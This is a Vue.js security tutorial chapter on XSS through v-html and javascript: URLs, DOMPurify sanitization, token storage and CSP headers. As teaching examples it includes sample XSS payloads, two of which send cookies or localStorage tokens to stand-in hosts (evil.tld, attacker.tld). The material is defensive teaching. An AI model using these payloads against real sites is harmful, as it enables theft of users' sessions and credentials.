---
title: "22 — Security"
description: "XSS auto-escaping vs `v-html`, DOMPurify sanitization, CSP configuration, credential handling, content security."
section: "Advanced"
tags: ["security"]
---

# 22 — Security

Vue protects your DOM by default: template interpolations (`{{ text }}`) create literal DOM text nodes, and attribute bindings (`:title="bio"`) assign properties directly so HTML tags in user input are displayed harmlessly rather than executed. Security breaches in Vue apps almost always happen at the **three escape hatches** where developers step around the framework: injecting raw strings via `v-html`, binding unvalidated URLs into `:href`, or storing sensitive tokens in `localStorage` where a single third-party script vulnerability can exfiltrate them. A pro closes all three doors with reactive sanitization, protocol allowlists, `HttpOnly` session cookies, and strict Content Security Policy (CSP) headers.

**Practice goal** · Display markup characters without interpreting them.

## Quick prediction

What happens in this Vue example?

::code-wrapper{language="html"}
```html
<p>{{ comment }}</p>
```
::

<details>
<summary>Check your reasoning</summary>

Even if `comment` is `<img src=x onerror=alert(1)>`, Vue sets `textContent` on the `<p>` node, rendering the literal characters safely on screen without parsing HTML or firing `onerror`. Never switch to `v-html` for plain user text.

</details>

## XSS — Auto-Escaping vs `v-html` Sanitization

| Binding Syntax | What Vue Does Under the Hood | Safe for Untrusted User Input? |
|---|---|---|
| `{{ userText }}` | Sets `Node.textContent` (never parsed as HTML) | **Yes** |
| `:alt="userText"` | Sets attribute/DOM property value | **Yes** (except URL attributes like `:href` / `:src`!) |
| `v-html="rawHtml"` | Assigns directly to `Element.innerHTML` | **No — immediate XSS vector** unless sanitized |

❌ **Naive `v-html` on user markdown or comments (executes arbitrary JS)**:

::code-wrapper{language="html"}
```html
<!-- ❌ If comment contains <img src=x onerror="fetch('https://evil.tld/?c='+document.cookie)">, JS runs! -->
<div v-html="comment" />
```
::

✅ **Pro fix — reactive `computed` sanitization with `DOMPurify`**:

::code-wrapper{language="html" filename="SafeComment.vue"}
```html
<script setup lang="ts">
import { computed } from 'vue'
import DOMPurify from 'dompurify'

const { rawHtml } = defineProps<{ rawHtml: string }>()
const safeHtml = computed(() =>
  DOMPurify.sanitize(rawHtml, {
    ALLOWED_TAGS: ['p', 'br', 'strong', 'em', 'code', 'pre', 'ul', 'li', 'a'],
    ALLOWED_ATTR: ['href'],
  })
)
</script>
<template>
  <div v-html="safeHtml" />
</template>
```
::

Wrapping `DOMPurify.sanitize` inside `computed()` guarantees every reactive prop change is scrubbed before touching `innerHTML`, stripping `<script>`, `onerror`, `<svg onload>`, and `javascript:` URIs.

## The Hidden XSS Vector — `:href` & `:src` Protocol Injection

Beginners assume `:href="userProfile.website"` is safe because Vue escapes HTML quotes. Escaping quotes does **not** stop `javascript:` URLs! If `website` is `"javascript:alert(document.cookie)"`, clicking the `<a>` tag executes the attacker's JavaScript inside your origin.

❌ **Naive dynamic link binding**:

::code-wrapper{language="html"}
```html
<a :href="user.websiteUrl">Visit Website</a>
```
::

✅ **Pro fix — parse and enforce an explicit `http:` / `https:` protocol allowlist**:

::code-wrapper{language="typescript" filename="safeUrl.ts"}
```typescript
export function toSafeUrl(raw: string): string {
  try {
    const parsed = new URL(raw, window.location.origin)
    return ['http:', 'https:', 'mailto:'].includes(parsed.protocol) ? parsed.href : '#'
  } catch {
    return '#'
  }
}
```
::

Always pair external links with `target="_blank" rel="noopener noreferrer"` so opened tabs cannot hijack `window.opener`.

## Credential Storage — Memory + `HttpOnly` Cookies

| Storage Location | Survives Tab Refresh? | Readable by XSS JS? | Sent on Cross-Site Requests (CSRF)? |
|---|---|---|---|
| `localStorage` / `sessionStorage` | Yes | **Yes (`localStorage.getItem`)** | No |
| JS-readable Cookie | Yes | **Yes (`document.cookie`)** | Depends on `SameSite` |
| **`HttpOnly; Secure; SameSite=Lax` Cookie** | **Yes** | **No — invisible to JS** | Protected on state-changing `POST` |
| **In-Memory Vue `ref()`** | No (rehydrated via silent refresh) | Harder to dump globally | No |

Keep long-lived refresh tokens strictly in `HttpOnly; Secure; SameSite=Strict` cookies managed by your backend, and hold short-lived access tokens only in an unexported in-memory `ref`:

::code-wrapper{language="typescript" filename="useAuth.ts"}
```typescript
const accessToken = ref<string | null>(null) // memory-only — never touches localStorage!

export function useAuth() {
  async function refreshSession() {
    const res = await fetch('/api/auth/refresh', { method: 'POST', credentials: 'include' })
    accessToken.value = res.ok ? (await res.json()).accessToken : null
  }
  return { accessToken: readonly(accessToken), refreshSession }
}
```
::

## Content Security Policy (CSP) & Vue Builds

A strong HTTP `Content-Security-Policy` header blocks inline scripts and unauthorized data exfiltration even if an XSS bug slips through:

::code-wrapper{language="typescript" filename="cspHeader.ts"}
```typescript
export const CSP_HEADER = [
  "default-src 'self'",
  "script-src 'self'",                // blocks inline <script> & eval(); works with precompiled SFCs!
  "style-src 'self' 'unsafe-inline'", // needed if components use runtime CSS v-bind() or transitions
  "connect-src 'self' https://api.example.com",
  "frame-ancestors 'none'",           // blocks clickjacking iframes
  "base-uri 'self'",
].join('; ')
```
::

Notice `script-src 'self'` without `'unsafe-eval'`: precompiled `.vue` Single-File Components compile templates into standard JS render functions at build time (`vue.runtime.esm-bundler.js`), so production Vue never calls `new Function()` or `eval()`!

## 💡 Tips & Tricks

- **Safety (Never Compile Untrusted Templates)**: Never concatenate user input into runtime Vue `template: '...'` strings using the full build (`vue.esm-bundler.js`)—server/client template injection equals full Remote Code Execution in the user's browser.
- **Safety (Client Validation ≠ Security)**: Form validation in Vue (`v-model` regexes, Zod schemas, `:disabled` buttons) exists purely for fast UX—anyone with `curl` bypasses your UI completely, so enforce authorization and parameterized SQL/ORM queries on the server.
- **Idiom (DOMPurify Link Hook)**: Register a one-time `DOMPurify.addHook('afterSanitizeAttributes', ...)` at app boot to automatically stamp `rel="noopener noreferrer"` onto every sanitized `<a>` tag.
- **Operations (Secrets Audit)**: Audit `.env` files in CI to verify no private API key starts with `VITE_` or `NUXT_PUBLIC_`—anything with those prefixes ships verbatim inside public browser chunks.

## ⚠️ Edge Cases & Gotchas

- **Gotcha (SSR `DOMPurify` Crash)**: Browser `dompurify` requires `window.document` and throws `TypeError: dompurify.sanitize is not a function` during Node/Nuxt SSR. Use `isomorphic-dompurify` (or sanitize on the server API before storing/returning HTML).
- **Gotcha (Markdown Parser HTML Pass-Through)**: Libraries like `marked` and `markdown-it` pass raw inline `<script>` and `<img onerror>` tags straight through into their HTML output! Always pipe `DOMPurify.sanitize(marked.parse(md))`, never `marked.parse(md)` alone.
- **Gotcha (`v-bind="userObject"` Attribute Clobbering)**: Spreading an untrusted JSON object onto an element via `v-bind="payload"` lets an attacker overwrite `:href`, `:src`, `id`, or `class` attributes arbitrarily. Destructure only explicit expected props.
- **Gotcha (SVG Upload XSS)**: Allowing users to upload `.svg` avatars and serving them from your own domain (`<a href="/uploads/avatar.svg">`) executes `<script>` tags embedded inside the SVG XML when opened directly! Serve user uploads from an isolated `Content-Disposition: attachment` or sandboxed CDN domain.

## 🔍 Spot the Bug

The developer escaped `<script>` tags by avoiding `v-html` and using standard Vue bindings, yet a security audit still flags a High-Severity Stored XSS vulnerability here. Where is it?

::code-wrapper{language="html" filename="AuthorBio.vue"}
```html
<script setup lang="ts">
defineProps<{ name: string; bio: string; portfolioUrl: string }>()
</script>
<template>
  <h3>{{ name }}</h3>
  <p>{{ bio }}</p>
  <a :href="portfolioUrl">View Portfolio</a>
</template>
```
::

<details>
<summary>Answer</summary>

`:href="portfolioUrl"` binds an unvalidated user string directly to an anchor's `href`. If a user saves `portfolioUrl` as `"javascript:fetch('https://attacker.tld/?t='+localStorage.token)"`, Vue renders that string into the `href` attribute and clicking **View Portfolio** executes the attacker's payload!

Validate the URL protocol through `new URL()` so only `http:` and `https:` schemes render:

::code-wrapper{language="html"}
```html
<a :href="/^https?:\/\//i.test(portfolioUrl) ? portfolioUrl : '#'" rel="noopener noreferrer">
  View Portfolio
</a>
```
::

</details>
